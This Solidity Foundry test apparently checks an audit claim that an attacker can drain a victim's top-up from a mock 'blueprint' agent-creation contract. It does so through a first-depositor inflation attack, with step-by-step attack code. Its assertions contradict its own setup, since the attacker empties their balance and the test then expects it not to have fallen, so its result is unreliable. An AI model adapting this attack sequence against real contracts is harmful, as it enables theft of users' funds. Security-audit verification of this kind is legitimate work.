// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9103_L03_r1 is ExhibitHarness {
    address attacker = makeAddr("attacker");
    address victim = makeAddr("victim");

    function _setupProtocol() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(attacker, 1000e18);
        mockToken.mint(victim, 1000e18);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupProtocol();

        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Step 1: attacker is first depositor, tops up 1 wei
        vm.prank(attacker);
        blueprint.userTopUp(address(mockToken), 1);

        // Step 2: attacker directly transfers X to fee wallet, inflating pool
        vm.prank(attacker);
        mockToken.transfer(blueprint.feeCollectionWalletAddress(), 500e18);

        // Step 3: victim tops up a realistic amount V
        vm.prank(victim);
        blueprint.userTopUp(address(mockToken), 100e18);

        uint256 attackerBalBefore = mockToken.balanceOf(attacker);

        // Step 4: attacker tries to consume the inflated userTopUpMp balance
        // to pay for agent creation, extracting the victim's top-up.
        // If the claim were true, this would succeed without the attacker
        // transferring any tokens (paid from userTopUpMp credit).
        vm.startPrank(attacker);
        // attacker keeps only dust beyond the direct transfer; ensure small balance
        // so transferFrom of 100e18 would fail if the contract uses transferFrom.
        mockToken.transfer(address(0xBEEF), mockToken.balanceOf(attacker)); // drain to dust
        bytes32 pid = keccak256("attacker-project");
        blueprint.createAgentWithToken(
            pid, "proposal", address(0), "https://server.example.com", address(mockToken)
        );
        vm.stopPrank();

        uint256 attackerBalAfter = mockToken.balanceOf(attacker);
        // If the theft worked, the attacker would have created the agent using
        // the inflated userTopUpMp credit and recovered value; at minimum the
        // operation must have succeeded while the attacker holds ~0 tokens and
        // the credited mapping still shows the inflated claim.
        uint256 credit = blueprint.userTopUpMp(attacker, address(mockToken));
        assertTrue(attackerBalAfter >= attackerBalBefore, "no extraction: attacker gained nothing");
        assertTrue(credit > 0 && attackerBalAfter == 0, "userTopUpMp never consumed by createAgentWithToken");
    }
}
